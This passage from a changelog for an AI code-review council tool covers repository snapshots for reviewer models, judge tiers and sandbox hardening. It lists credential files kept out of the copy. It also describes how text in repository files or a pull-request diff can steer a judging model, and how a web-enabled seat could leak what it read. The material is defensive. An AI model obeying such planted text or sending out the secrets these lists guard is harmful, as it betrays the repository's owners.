  after a rate-limit or overload failure was routed as if no gateway had been given, on every
  fan-out leg and every council seat and judge leg (the chair and debate legs never substitute), so
  a run on `--gateway direct` could send it through OpenRouter and the reverse. It is now routed
  under the run's gateway setting (`--gateway direct` or `--gateway openrouter`, else
  `routing.prefer: "openrouter"` in your configuration), the setting its seats were routed under.
  A substitute that cannot be routed under it is not launched, and the next entry of the chain is
  tried instead (a skipped entry does not count against `maxSubstitutions`); when none routes, the
  leg keeps its failure. The leg records
  every skipped entry in `fallbackSkipped.candidates`, with why it was skipped (`not-routed`, with
  the router's own reason when it gave one, so a typo in `fallbacks.chains` is not mistaken for a
  gateway problem; or `over-cap`, with the cap that applied). A substitute that cannot be routed on
  a run with neither setting is recorded the same way and still ends the leg's substitutions. A
  fan-out puts one `Notice:` per leg in the wave's `notices`. A council run, from the command line
  or over MCP, records one `Note:` per leg on the `fallback-skipped` channel (`kind: "info"`: the
  leg's own loss keeps its own note and exit code) in `run.json` and wherever the run's notes are
  shown.
- **A copy step that fails on an unexpected error no longer records the error's message.** The recorded reason (`run.json` `treeSkipped.reason`, the refusal of a typed tree flag, and the MCP status) gave the error's message, or for some steps its code, and a file system error's message holds a path in your repository. These failures now name the error's type and code only, for example `(Error, code EACCES)` or `(TypeError)`: the check before the copy (`the check before the copy failed (...)`), a throw from the copy builder (`the copy failed (...)`), reading or copying the files of a git source (`the snapshot failed (...)`), making the copy's folder (`cannot create the snapshot folder (...)`, or for `--tree-from` `cannot create the snapshot folder under <temp folder> (...)`; both said the bare code before, for example `(ENOENT)`), and for `--tree-from` the copy itself (`the copy of --tree-from <dir> failed (...)`). Two kinds of reason still carry text that is not amicus's own: git's own error output (for example `git could not list the files (<git's message>)`, which can quote a path), and a failure to start git (the system's error text, which can name the git program's path). Some reasons still name a folder, as before: a reason that the project folder is not inside a git repository, or that git could not read it, names that folder; the `--tree-from` reasons name the prepared folder you typed, by its full path (`--tree-from <dir> is not a readable folder`, `the copy of --tree-from <dir> failed (...)`), and `--tree-from cannot read <folder> (<code>)` names a folder inside it; and a failure to make the copy's folder for `--tree-from` names the temporary folder.
- **On git older than 2.45, the notice for a skipped default copy of a partial clone no longer suggests `--tree`**, which is refused for the same reason. The reason in its brackets already says what to do (`use --tree-from <dir> on a prepared folder, or upgrade git to 2.45 or later`), and the notice now ends `; pass --no-tree to silence this notice.` A typed `--tree` refused for this reason now names `--tree` too (`... (from --tree)`), as other refusals of a typed flag do: the advice's own `--tree-from` had hidden it.
- **A source file swapped while the copy is made is left out, not followed.** Each file is now opened and checked to be the same regular file amicus checked a moment before (its identity on disk); one swapped for a link or for another file in between is left out and counted as `not regular files`. Before, it was read by name, so a link put there in that moment was followed. The swap for another file was measured on Windows 11 (NTFS, 2026-12-10): 50 of 50 replaced files had a different file id, which this check refuses. The swap for a link is exercised by a test that runs where a symlink can be created; on that Windows machine none could be, so it was not measured there. The read stops once a file passes the size cap, so a file growing during the copy cannot be buffered whole.

### Known limits of this release

- **A judge that can read is not a check that a finding is true.** In the probe run before
  this release (2026-12-10, one repository), a
  judge opened the file a false claim rested on and still agreed with it, and one model opened no
  files when the briefing already carried the source it needed.
- **Text inside a file a judge opens reaches that judge as written.** A file in the repository can
  hold text meant to steer a model, and a judge or debate leg that opens it reads that text. The
  instruction files the engine would load (`AGENTS.md`, `CLAUDE.md`, `CONTEXT.md`) are left out of
  the copy; nothing checks other files for such text, and no test has measured whether a judge
  follows it. Seats have had the same exposure since 4.19.0. The chair opens no files.
- **A judge that read the copy does not lift a raiser's `unchecked` mark.** Only judges given the
  whole material do.
- **Where judge confinement has been measured.** Windows, by zero-spend probes (24 of 24 cases
  gave the same outcome for the judge agent as for the seat agent) and two paid end-to-end runs on
  2026-12-10. Linux: the keyless canaries in CI run the judge agent through the same confinement
  probes as the seat agent. macOS runs the unit suite only.
- **The Council Review GitHub Action still makes no copy** (#307 step 5), so its judges do not read.
- **Races the copy still does not catch.** A folder above a file swapped for a link between amicus's check of that folder and its check of the file; a `.git` created above the copy after the launch check; a change to the repository between the check and the copy; and, on a run started over MCP, a second name given to a file after its first check (the hard-link test is made once, before the read). On every platform the identity check rests on the file id the file system reports, compared exactly (bigint): a file whose id is 0 is left out, but on a file system that gives distinct files the same non-zero id the check cannot tell a swap; which file systems do so was not measured (NTFS was measured, on Windows 11 on 2026-12-10: 50 of 50 replaced files got a different id). The session-file reader (`src/utils/run-file-read.js`) and `src/utils/process-record-io.js` make the same identity check on plain numbers, which can lose the low bits of a Windows file id; moving them to bigint is a follow-up.

## [4.19.0] - 2026-12-09

A council release about what review seats can read. A review run inside a git repository, started
from the command line or through the MCP server, now gives its seats a temporary copy of the files
git tracks, with `read`, `glob` and `grep`, so a seat can open the code a finding depends on instead
of taking the briefing's word for it. This changes what leaves your machine: every file a seat opens
goes to that seat's model provider, and the reviews that quote it go to the judges and the chair.
Such runs take longer and cost more. `--no-tree` (over MCP, `tree: "none"`) keeps the seats on the
briefing alone. The copy leaves out secret and credential files by name, instruction and engine
configuration files, the `.git` folder and amicus's own records; judges do not read it yet (#307
step 4). Two Security changes apply to every run that uses amicus's council agents, `--no-tree` and
task runs included: no council agent can read the engine's tool-output folder, and a run stops before
launch when an engine configuration it loads gives a council agent an `external_directory` entry
that allows or asks.

### Changed

- **Upgrade note: a review run started from the CLI inside a git repository now gives its seats a
  copy of the repository by default (#307).** Before this release such a run gave its seats no tools
  and they saw only the briefing. Now a plain `amicus council run` review inside a git repository
  gives its seats a copy of the files git **tracks** in the repository's top folder (their
  working-tree content, uncommitted edits included), read with `read`, `glob` and `grep`. Files git
  does not track are not in it: **a new file you have not `git add`ed is invisible to the seats on a
  default run**; a typed `--tree` adds the untracked files git does not ignore. **More of the
  repository leaves your machine** than a hand-packed briefing sends: every file a seat opens or
  searches goes to that seat's provider, in addition to the briefing (secret-named files are left
  out; a secret inside another file is not). **Runs take longer and cost more:** in the pre-release
  probe a run with a glm seat took 11 to 20 minutes against about 7 for a briefing-only run (a kimi
  arm took 11 to 42 minutes). Pass `--no-tree` to keep the seats on the briefing alone.
  - **Runs that get no copy:** task runs; runs with `--no-tree`; runs outside a git repository (one
    Notice, and a `treeSkipped` entry in `run.json`); review runs with `--agent` or a local
    `--tools` id (inside a git repository, one Notice that no copy was made because their seats use
    local tools on the live project, and a `treeSkipped` entry); and the Council Review GitHub
    Action, which runs without a checkout and so takes the outside-a-repository path. The Security
    changes below apply to all of these except `--agent` runs, which register no council agents.
  - **When the default copy cannot be made, the run goes ahead briefing-only with one Notice.** The
    reasons include: over the caps (judged from the file listing before anything is copied); a
    partial clone on git older than 2.45; git missing, refusing the folder, failing to list the files
    or timing out, each named; no temporary folder; a temporary folder inside a git repository; a
    repository top that is or contains your home folder, or a home folder amicus cannot determine; a
    repository top inside a folder the copy leaves out whole or below an earlier amicus record; and a
    copy that would be empty. A typed tree flag refuses in those cases instead, except the two
    home-folder ones, where a typed `--tree` or `--tree-ref` copies.
  - **The same holds when the engine refuses the default copy before launch**, for any reason (an
    unusable copy folder, a `.git` above it, the placement rule, an engine that cannot list its
    tools, or council agents the engine rendered differently), provided the same run with no copy
    passes the engine's launch checks; if it does not, the run stops with that no-copy refusal. The
    skipped Notice names a short reason chosen for each refusal, never the refusal's own sentence.
  - A run that makes the copy prints a Notice naming the repository top and the file count, and one
    naming what was withheld, once the engine has accepted the copy. A `--tools webfetch`,
    `websearch` or `todowrite` review run also gains the copy.
- **Upgrade note: a review started with `amicus_council_run` now sends repository files to the seat
  models' providers (#307).** Inside a git repository it makes the same default copy as the CLI, of
  the files git tracks (current content, uncommitted edits included). Before this release such a run
  gave its seats the briefing alone. The copy is made only when the repository's top folder is at or
  below a folder the MCP client opened, a folder `AMICUS_PROJECT_ROOTS` lists, the project folder, or
  the system temp folder. The project folder counts only when it lies at or below one of those,
  `AMICUS_PROJECT_DIR` or the folder the server was started in. None of the folders named here counts
  when it is or holds your home folder. Otherwise the run goes ahead on the briefing alone and the
  `tree` field says why (for this rule, with the remedy). Pass `tree: "none"` to send the briefing
  alone. Task runs never get a copy, and a run with `agent` is started with no copy, so its `tree`
  field reads `none` once its seats are recorded (`pending` before). Reference:
  [docs/council.md](./docs/council.md#seats-read-a-copy-of-the-repository).
- **`--agent` on a review run is deprecated (#307).** The CLI prints a Notice. It will be removed for
  review runs once judges can read a copy; task runs keep it.
- **A tool-using seat measured to do badly prints a caution (#307).** A tree run with a bench seat
  whose alias or model id names `kimi` (at the start, or after `/` or `-`) prints `Notice: ... did
  poorly as a tool-using seat when measured (timeouts, lost seats, cost); consider another model for
  that seat, or --no-tree.` The run goes ahead.
- **A tree run's run folder stays inside the project, as for any run without a local tool.** Seats
  read a copy, not the live folder, so the rule that a run with a local `--tools` id keeps its run
  folder outside the project does not apply to them.
- **The second-opinion skill says what the seats can read, before and after a review (#307).**
  Before it launches a review inside a git repository, the skill tells you the seats will read a copy
  of the tracked files, that the files they open go to their providers, and that the run takes about
  11 to 20 minutes instead of about 7, and offers a briefing-only run (`--no-tree`, `tree: "none"`).
  A run with `--agent` or a local `--tools` id, and the 1-model path, are described as reading the
  live project folder, and a run that opts into `webfetch` or `websearch` as able to send what a
  seat read to a web host or search provider. After an MCP launch it reads the `tree` field: a `skipped` copy is reported
  with its reason before any finding, and findings that rest on a file the briefing does not include
  are then treated as unchecked; a tree `error` is met with the offer of a briefing-only run.
- **`PRIVACY.md` and the site's privacy page describe the repository copy.** Which files a seat may
  send to which providers, what the copy leaves out, where it is kept, and how to turn it off. The
  policy's effective date is this release's.
- **The merge-gating council bench seats Gemini 4 Hydrogen in place of qwen.** On PR 317 qwen wrote no
  review in two rounds (it spent its whole 64,000-token output budget on reasoning), so both rounds
  ran on 3 of 4 seats. The CI alias map gains `gemini-hydrogen` (`openrouter/google/gemini-4-hydrogen`);
  `qwen` stays in the map but is off the default bench. `gemini-hydrogen` is not a shipped alias, so a
  repository that calls the reusable workflow with the default bench needs it in its own
  `.github/amicus-ci-aliases.json`; without it the pre-flight stops the run before any spend.
- **The general launch-check refusal names the trust setting.** When the engine renders the council
  agents differently from what amicus registered, the refusal now says which trusted configuration
  can cause it and offers `--no-trust-project-config`.

### Added

- **Review seats can read a copy of the repository: `--tree`, `--tree-ref <ref>`, `--tree-from <dir>`
  and `--no-tree` on `council run` (#307, step 3a).** A review run can give its stage-1 seats `read`,
  `glob` and `grep` on a temporary copy ("tree snapshot"). `--tree` copies the working tree (tracked
  files and untracked files git does not ignore), `--tree-ref <ref>` the files git stores at a branch,
  tag, commit or other ref (git objects are read, nothing is checked out), `--tree-from <dir>` a
  prepared folder. Give at most one. `--tree` and `--tree-ref` copy the repository's top folder
  wherever the run starts. The copy is capped at 20,000 files and 200 MB (`AMICUS_TREE_MAX_FILES`,
  `AMICUS_TREE_MAX_MB`) and removed when the run ends; a run killed hard leaves it in the temporary
  folder until a later run that makes a copy removes it. That sweep removes only a copy whose owner
  file (`amicus-tree-<six>.owner.json`, beside the folder) names a process that is no longer running
  and that is more than 24 hours old; a folder without one, or the copy of a run still going, is never
  removed; an owner file whose folder is already gone is removed under the same conditions. A process
  id the system has given to a new process counts as running, so such a copy stays until that process
  exits. The copy is protected only by the temporary folder's own permissions (mode 0700 on Linux and
  macOS; on Windows the temporary folder's access list). `--no-tree` (or `--tree=false`) makes a run
  with no copy. `--tree`, `--tree-ref` and `--tree-from` are for review runs only and are refused
  together with `--agent` or a local `--tools` id. Reference:
  [docs/council.md](./docs/council.md#seats-read-a-copy-of-the-repository).
- **What the copy leaves out.**
  - Secret files (`*.env`, `*.env.*`, `*.envrc`) and the common credential files (`.npmrc`, `.netrc`,
    `.git-credentials`, `.gitcookies`, `.htpasswd`, SSH private keys under their standard names
    including `id_ecdsa_sk` and `id_ed25519_sk`, `*.pem`, `*.key`, `.aws/credentials`, `.kube/config`,
    `.claude/settings.local.json`, Terraform variable and state files, Yarn's `.yarnrc` and
    `.yarnrc.yml`, `secrets.yml`, `credentials.json`, the `.ssh/`, `.gnupg/` and `.config/gcloud/`
    folders, and the rest of the list in docs/council.md). A rule naming a parent folder
    (`.aws/credentials`, `.kube/config`, ...) also matches when that parent is the source folder
    itself. Secrets in ordinary files are not detected and are copied (`gradle.properties`, say, is an
    ordinary build file and is copied), and so is a private key under a name of your own that
    matches none of the listed names or extensions.
  - Engine configuration (`opencode.json`, `opencode.jsonc`, `.opencode`), and `AGENTS.md`,
    `CLAUDE.md` and `CONTEXT.md` (the engine would load them as instructions).
  - The `.git` folder, links and other files that are not regular files, untracked files git ignores,
    and unreadable files and unsafe names (skipped and counted). Submodule contents are not in the
    copy, and with `--tree-ref` an LFS file is its pointer text.
  - **amicus's own records,** so a seat cannot read another reviewer's opinion, an earlier verdict or
    the label map: this run's `--claude-review` file, `--out-dir` and `--coverage` file,
    `.claude/amicus_sessions/`, and earlier council records found by what they are: a folder that
    directly holds an amicus `run.json` or `verdict.json`, whatever it is called (at the top of the
    copy, only those record files and the files the council writes beside them; for a working-tree
    copy, such a file that git ignores is looked for on disk in every folder above a copied file),
    `*-council` or `*-council-<n>` folders that hold `review-*.md`, and `council-<8 hex>` folders that
    hold a file the council writers write (the name alone leaves nothing out). The briefing file is
    not left out.
  - A source that is or lies inside a folder the copy leaves out whole (`.ssh`, `.gnupg`, `.git`,
    `.opencode`, `.config/gcloud`, `.claude/amicus_sessions`, a council record folder, or a folder of
    any name above the source that directly holds an amicus `run.json` or `verdict.json`) is refused
    (the default copy is skipped); a folder above the source that cannot be checked refuses too, and
    says so. A `--tree-from` folder the copy leaves out whole is not copied (it is only scanned for
    amicus records), and is counted once, so an unreadable one does not stop the copy.
- **git sources are read with care.** git runs without your `GIT_*` variables (except
  `GIT_CEILING_DIRECTORIES`) and is told not to fetch missing objects. On git older than 2.45 a
  partial clone is refused as a git source (it could fetch from its remote and run the repository's
  transport commands); use `--tree-from`. The configuration git uses for the repository is read as a
  whole, and a value in any scope counts (the repository's own config, files it includes, and your
  global or system config); only a set value counts. `extensions.partialClone` names a remote, so any
  value but an empty one counts, `false` included; `remote.<name>.promisor=false` is not a partial
  clone. With git 2.45 or later a `--tree-ref` copy of a partial clone that lacks some files'
  content goes ahead without those files, and counts them as `missing` in its Notice, its record and
  the coverage line. A `--tree-from` folder is checked again just before each of its folders is read,
  and one found swapped for a link is not followed; a copied file is whole or absent (a write that
  fails part-way removes what it wrote and is counted `unreadable`).
- **A copy whose temporary folder sits inside a git repository is refused or skipped (#307).** The
  engine treats every path in the git repository that holds a seat's folder as inside it (measured),
  so a copy whose temporary folder sits inside a repository (a home folder that is a git repository,
  say) would not confine the seats. Such a run refuses a typed tree flag, with the hint to point
  `TMP`/`TEMP` or `TMPDIR` outside any repository, and skips the default copy with that reason in its
  Notice.
- **The seat is told what its copy holds.** A tree seat's prompt says its tools are `glob`, `grep`
  and `read` (plus any tool the run opted in) and that it has no others, names what its copy leaves
  out (worded per source: a `--tree-ref` copy is "the files git stores at the ref under review",
  which for a stash entry can include untracked or ignored files), and says to report "could not
  see", never "does not exist", for something it cannot find. It also says: before rating a finding
  major or blocker, open the code it depends on, and if that cannot be opened, add the `unchecked`
  note naming what could not be opened. So tree runs can put more findings in the Unchecked tier than
  briefing-only runs.
- **The coverage record gains `tree` (#307).** On a run that gave seats a copy, `run.json` and
  `verdict.json` carry `coverage.tree` (`source`, `files`, `bytes`; `ref` and `commit` for a
  `--tree-ref` copy, a `ref` over 200 characters cut; and when present `scope` (`tracked` or `all`,
  working tree only), `missing` and `notRegular`; no path), `access` is `tree`, and the `Coverage:`
  line in `report.html` and the fold reads `seats could read a copy of the repository (...) with
  <the seats' tools>` (`glob, grep, read`, plus any other tool the run opted in: `webfetch`,
  `websearch`, `todowrite`). The Council Review PR comment keeps its own coverage text. Runs without a
  copy are unchanged.
- **`run.json` records the copy's outcome.** A top-level `tree` (the same path-free record as
  `coverage.tree`) on a run that made one, which also lists its seats' tools in `seatTools`;
  `treeSkipped` with a `reason` on a review run whose default copy was skipped (runs outside a git
  repository, `--agent` or local `--tools` runs inside one, and a default copy the engine refused
  before launch; not a `--no-tree` run); `error.tree: true` on an MCP copy refusal; and a short
  `error.reason` on every pre-launch seat-tool refusal.
- **`amicus_council_run` takes `tree` and `treeRef`, and `amicus_status` and `amicus_wait` return a
  `tree` field (#307, step 3b).** `tree: "working"` also copies untracked files git does not ignore;
  `tree: "none"` sends the briefing alone; `treeRef: "<ref>"` copies the files at a git ref. A typed
  copy that cannot be made, or lies outside the folders amicus reads over MCP, ends the run with
  status `error`. `tree` with `treeRef` is refused at once, and so is `tree: "working"` or `treeRef`
  with `agent` or on a task run (`tree: "none"` is accepted with either). There is no prepared folder
  over MCP. The launch result carries `tree.requested` (`default`, `working`, `ref` or `none`), and
  the tool's description says that a review in a git repository sends repository files to the seat
  providers. The `tree` field has state `copied` (with `source`, `files`, `bytes`, `scope` or `ref`,
  and `notRegular` when above zero), `skipped` (with a `reason`), `none` or `pending`. A `treeRef`
  copy is made only from an ordinary repository, one whose `.git` is a real folder at its top with no
  shared, redirected or linked git data: a linked worktree,
  a submodule checkout and a clone that shares another repository's objects are refused (use
  `tree: "working"` there). Over MCP a working file that has a second name on disk (a hard link) is
  left out of the copy and counted. In what `amicus_status` and `amicus_wait` return, amicus's own
  reasons name the MCP inputs (`treeRef`, `tree: "none"`, `tree: "working"`) instead of the CLI
  flags, never advise the CLI-only `--tree-from`, and report a folder path as it is. The server
  passes the folders it reads from to the run as an internal `--tree-roots` flag, which is not a tool
  argument.

### Security

- **A council seat can no longer read the engine's tool-output folder (#307).** Measured on opencode
  1.18.15: the engine added an allow for `<data>/opencode/tool-output/*` after a seat's deny, so a
  seat scoped to a folder could read, list and search the cut-off tool outputs of your other engine
  sessions, and amicus exempted that allow in 4.9.8. Every council agent now denies that folder by
  name, which makes the engine add no allow of its own. A `webfetch` seat that can also read can no
  longer read back the saved full copy of a long page. It relies on engine behaviour found by
  measurement.
- **The launch check no longer exempts any `external_directory` allow.** If an allow for the
  tool-output folder comes back, or a trusted project's `opencode.json` adds an `external_directory`
  entry that allows or asks for a folder, the run is refused before any seat starts. The refusal for the
  tool-output folder names both folder patterns.

  **Upgrade note:** a council run now stops before launch when an engine configuration it loads gives
  amicus's `council-seat` or `council-support` agent an `external_directory` entry that allows or asks;
  under 4.18.0 such an entry had no effect (amicus registered a plain `deny`, which the engine did not
  merge with it). This affects review runs (`--no-tree` included), task runs and runs started through
  the MCP server, whenever such a file is loaded: a project's own `opencode.json` (loaded only when
  project configuration is trusted) or your global engine configuration. It does not affect `--agent`
  runs (they register no council agents) or the Council Review GitHub Action (it loads no such file).
  The refusal names the entry; remove it, or run with `--no-trust-project-config` when it is the
  project's file.

### Known limits of this release

- **Where the confinement has been measured.** Windows, by hand and by two paid acceptance runs (one
  CLI-started, one MCP-started, 2026-12-07 and 2026-12-09): every seat session was created in the
  copy, every read stayed inside it, and every attempt to reach outside it was refused. Linux, by the
  keyless canaries in CI. macOS runs the unit suite only. The environment a real desktop MCP client
  gives the server is not measured, and the partial-clone refusal on git older than 2.45 has not been
  exercised by a review that attacked it.
- **The confinement relies on engine behaviour found by measurement** (opencode 1.18.15). The launch
  check and the canaries are the tripwires; a future engine could widen access through a mechanism
  they do not watch.
- **Races are not caught.** A `.git` created above the copy after the launch check, a change to the
  repository between the check and the copy, or a file swapped for a link between its check and its
  read.
- **A seat with a web tool can send what it read to the web.** A review run that opts into
  `webfetch` or `websearch` also gets the read tools on the copy, so such a seat can put what it
  read into a web address or a search query, which then reaches that web host or search provider.
  Before this release such a run had no read tool.
- **Detection is by name and shape.** Secrets inside ordinary files are copied, and so is a private
  key saved under a name of your own (`id_rsa_github`, `deploy_key`). On a case-sensitive
  filesystem, a record file with unusual capitalisation that git ignores, or that sits above the
  source, is not detected. Over MCP a `treeRef` copy is not checked for git object files that are
  hard links to another repository's.
- **Judges and the chair do not read the copy** (#307 step 4), and the Council Review GitHub Action
  makes no copy (#307 step 5).
- **The three `cross-spawn` 7.0.6 advisories stated for 4.18.0 are still open** in the locked
  production tree: no dependency changed in this release, and the engine SDK still pins that version
  (BACKLOG B-ENG-7).

## [4.18.0] - 2026-12-06

A council release about what a review could and could not check. A judge can now say a claim rests on
something it was not shown, a seat can say the same about its own finding, and such findings land in
their own tier instead of reaching Confirmed on agreement alone. Review judges are shown the material
the seats reviewed, every run records what the council was given, and a seat that runs out of output
room is retried once at double the budget. Two changes can alter what a CI gate or a script sees:
briefing-only runs may show fewer Confirmed findings, and a seat whose findings never reached the
tally now makes the run exit 2.

### Added

- **A judge can vote `unverifiable`, a seat can mark a finding `unchecked`, and a finding can land
  in a fifth tier, `Unchecked` (#307).** `unverifiable` means the claim depends on something
  the judge has not been shown, so it cannot tell whether it is true (a judge who can check the
  claim from what it was given is told to check it and vote agree or dispute); it counts as neither agree nor
  dispute and is recorded as `basis.u`, present only when at least one peer judge voted it. A seat's
  finding may carry an optional `unchecked` string: one sentence naming the thing the seat was not
  shown that would make the claim false if it turned out differently. Seats are told not to use it for
  assumptions about how an attack would be carried out, for details that do not change whether the claim
  is true, or for a claim they checked against what they could see. The tier rule is applied in this order: Disputed first, exactly as
  before (`d >= 2` and `d > a`); otherwise a finding is Unchecked when its
  raiser marked it and the mark was not lifted, or when it drew at least one `unverifiable` vote and at
  least as many of them as agrees, and no peer disputed it; otherwise the earlier rules apply. A finding that
  would be Unchecked but for a dispute is Contested (never promoted to Confirmed), so the debate round can
  reopen it. A raiser's mark is lifted when at least two peers agree and the judges were given the
  whole material, not a cut one (below): such a finding is tiered by the ordinary rules, as if it had not been marked, keeps its `unchecked` string in `tally.json` and
  `verdict.json`, and the reports print the note under its tier as `Raiser's note (could not check at the
  time): <text>`. In `report.md` the note is printed as a code span, so Markdown inside it cannot render. One agreeing peer does not lift a mark, and a hand-assembled tally input
  (`amicus council tally`, MCP `amicus_council_tally`) lifts only when its `meta.judgeMaterial` is
  `true`, a key the engine writes (emit-when-true) when the judge bundle carried the whole non-empty briefing (a briefing cut at the cap omits it, so its marks stay).
  Unchecked findings get their own section in the reports and the PR
  comment, with the raiser's note; they get no inline PR annotation, which stays Confirmed-only;
  debate does not reopen them; the chair may name one as "check before merge" but may not rest
  "Fix these first" or "Fundamental rethink" on Unchecked findings alone; and in the reliability
  ledger they count like a Singleton, in the denominator of both rates and in neither numerator.
  `tierCounts.Unchecked` appears only when at least one finding is in the tier. The `second-opinion`
  skill, `docs/council.md` and the README list the new vote and tier.
- **A run records what the council was shown (#307).** Every new run writes a `coverage` record to
  `run.json` and `verdict.json`: `access` (`briefing-only`, or `tree` when the run granted seats
  local tools or used `--agent`), the `tools` granted to seats and to judges, and `parts` with the
  briefing's size in bytes, the characters of it prepared for the judges (`judgeMaterial`) and, when you declare them, the bytes and files shown of the total.
  Declare the totals with `--coverage <file.json>` (four non-negative whole numbers, `bytesShown`,
  `bytesTotal`, `filesShown`, `filesTotal`, each shown no larger than its total) or with the
  `coverage` object on the MCP tool `amicus_council_run`; a bad file is refused before any model
  is launched. amicus records the numbers and does not measure them. The reports and the Workspace
  print one `Coverage: ...` line, and a rebuild with `council verdict` or `amicus_verdict` keeps
  the run folder's record. Documents from older runs carry none and print no such line.
- **The council-review CI workflow shows both when a run has them (#307).** The PR comment gains
  an Unchecked column in its tier table and an Unchecked section, and the workflow passes `--coverage` and prints the coverage line
  in the comment footer when the installed amicus supports the flag and the run produced a
  record. With a verdict that has none of the new keys, or an older amicus, the comment is what it
  was.
- **Three MCP tool inputs change (#307).** `amicus_verdict` gains an optional `coverage` object, which
  is carried into the rebuilt verdict; `amicus_council_tally` accepts an optional `unchecked` string
  on each finding; and its adjudication `verdict` enum gains `unverifiable`. Calls that use none of
  them are unchanged. `amicus_council_run` also gains `coverage`, described above.

### Changed

- **Review judges are now shown the material the seats reviewed (#307).** The review judge bundle
  used to hold the findings index and the anonymized reviews and nothing else, so a judge could not
  check a finding against the code or text it was about. It now ends with the run's briefing, in the
  same outbound fence the task bundle uses (the text is marked as reference material, not
  instructions, and a fence tag inside it is neutralized), and Task B says to check each finding
  against it before voting. A run whose briefing is empty gets the bundle it got before. Judge legs now carry the briefing, so
  their input tokens grow by about the size of the briefing, on top of the reviews; the `--max-cost`
  estimate reads the size of the prompt it is launching, so it counts that. The material is capped at 300,000 characters: a longer briefing is cut at the last line break
  within 2,000 characters before the cap (else exactly at the cap), the last line inside the fence says
  how much was shown (`[material cut to fit: <shown> of <total> characters shown; the rest was not
  shown to you]`), and the run prints one `Note:` on the new `judge-material-cut` channel (`kind: "info"`:
  the exit code does not move) and records `judgeMaterial: {shown, total}` in `coverage`, which the
  `Coverage:` line then prints (`; judges: no tools, material prepared for judges in full`, or `material prepared for judges: <n> of <m>
  characters` when cut; it records what was prepared at the start of the run, so a run that stops before cross-review still carries it). Below the cap a large briefing still enlarges every judge prompt by about its size. The judge repair prompt and the
  debate defense and re-vote prompts are unchanged and do not carry the material.
  **What this exposes:** the material is the briefing, which in the review workflow is the pull
  request's diff, written by the PR's author. It is shown to judges inside a fence with a lead-in
  saying it is reference material, but text inside it can still try to steer a judge's votes or
  imitate the bundle's own headings, and nothing but the fence and the lead-in stops that. Seats and
  task-mode judges have the same exposure to the briefing they are given.
- **Briefing-only runs may show fewer Confirmed findings than before (#307).** Judges are now told
  to vote `unverifiable` rather than `agree` when a claim depends on something they have not been
  shown, and a review seat sees only the briefing unless the run grants it tools (`--tools`, or
  `--agent`). A finding whose claim rests on code or facts outside the briefing may now draw
  `unverifiable` votes instead of agrees, and lands in Unchecked when those votes are at least as many as
  the agrees and nobody disputed it. A claim that the briefing lets a judge check is not affected by this. Runs already on disk read the same: a run with no `unchecked` mark and no
  `unverifiable` vote produces the same tiers, the same JSON documents (apart from the new `coverage` record in `run.json` and `verdict.json` and the new `meta.judgeMaterial: true` in `tally-input.json` and `tally.json`) and the same `report.md` as
  before apart from the one `Coverage:` line; `report.html` gains that line and two inlined CSS token lines. The `second-opinion` skill no longer
  says seats can read files the briefing names: the material has to be inline, and a claim that
  would be false if something not shown turned out differently should be marked `unchecked`.
- **What this does to a CI gate (#307).** Review judges are shown the briefing's material, so a
  claim the briefing lets them check is voted on as before. A claim that rests on code outside the
  briefing may still move from Confirmed to Unchecked on a briefing-only run, and the council-review
  workflow's inline PR annotations are Confirmed-only, so there may be fewer of them. The chair is
  told not to rest "Fix these first" or "Fundamental rethink" on Unchecked findings alone, so a
  workflow whose `fail_on` input is `fix` (fail unless the chair says "Ship it") or `rethink`
  (fail only on "Fundamental rethink") may pass more often than before. `fail_on: none` is
  unaffected. The comment lists the Unchecked findings with the seat's note, so they stay visible.
- **The `second-opinion` skill's model notes gain two entries on tool-using seats.** Measured over two
  sets of eight review runs with `--tools read,glob,grep`: kimi is a bad choice for a seat that uses
  tools (timeouts, a lost seat, cost), and glm-5.3 held up in the same seat.

- **A council seat that runs out of output room is relaunched once at double the budget.** A Stage-1
  seat (bench, critic or lens) that ends `error` with an `OUTPUT_LENGTH:` reason used to be a lost
  seat with no retry. It is now relaunched once at twice the output budget its
  first attempt ran at: your `outputBudget`, else an `OPENCODE_EXPERIMENTAL_OUTPUT_TOKEN_MAX` you
  exported, else the engine's 32,000. If the retry delivers, the `Recovered:` line names the budget
  (`... and was relaunched once at 64000 output tokens`) and the run exits 0, unless the healed
  review has no valid findings block and its findings repairs, which run at the same doubled budget
  (see Fixed below), fail too: then the seat's findings never reach the tally, a
  `findings-lost` notice corrects the `Recovered:` line and says where the repairs ran, and the
  run exits 2 (see Fixed below); if it dies too, the seat
  is lost as before, with no third attempt, and its notice names the reservation it was retried at
  (`its once-only retry at 64000 output tokens also ended ...`), whatever killed it — a credit
  refusal included. The retry runs on one engine of its own, started at the
  larger budget and verified exactly as the run's own engine is before any seat is launched on it.
  The retry does not run, and the seat's notice says why, when the budget the seat ran at is not
  known, when the model's output ceiling in Amicus's catalog is less than double that budget (so doubling could only be
  clamped to nearly the same budget), when `--max-cost` has no room
  left (including a launch the pre-launch estimate, taken at the doubled budget, refuses), when the
  retry's engine did not start, or when it could not be verified (a separate notice
  then quotes the engine's error). A retry is never requested at the same budget, but the engine
  applies its own per-model output ceiling too (its own models.dev copy, which can differ from
  Amicus's catalog), so a retry that passes the check can still be reserved below the doubled
  figure, and one whose ceiling is unknown (no catalog entry, or a CI runner, which has no catalog)
  is requested as it is and can be wasted and billed; the notes and the ledger name the budget
  requested. With
  `outputBudget` set, the retry doubles it, and OpenRouter checks that reservation against your
  remaining credit before serving. A fanout leg's spend-ledger row now records the output budget
  its engine was started with as an optional `outputBudget` field (`amicus spend --rows`), so the retry's row
  shows the doubled figure; older rows, and rows from an engine with no stated budget, carry no such
  field. The `OUTPUT_LENGTH` reason and the cut-review note now say
  `raise outputBudget in config.json or lower the reasoning effort`. A run in which no seat dies this
  way is unchanged. See "When a seat runs out of room" in `docs/configuration.md`. (#309)

### Fixed

- **A council seat whose findings never reached the tally is announced, and the run exits 2.** When a
  Stage-1 seat's review (bench, critic or lens; first attempt or retried) had no valid findings block
  and both findings repairs failed, or were skipped because `--max-cost` had no room, the seat's prose
  still reached the judges and the chair but it contributed no findings, and nothing said so: no
  notice, no "What was lost" row, exit 0. Now one `Notice: seat <seat>'s findings did not reach the
  tally — …` per such seat names each repair's outcome (or `skipped: --max-cost had no room`), is
  recorded in `run.json` and `verdict.json` `degrades[]` on the new `findings-lost` channel, is listed
  under "What was lost" in the report and on the end-of-run notice line (`N of M seats' findings did not
  reach the tally (<seats>)`), and makes the run exit degraded (2). The seat still counts as reviewed
  in `seatsReviewed`, and it is not a lost seat (`seatLoss` and the CI's lost-seat list do not count it).
  A repair that succeeded or was refused, a seat with a valid block, and a dead seat are reported as
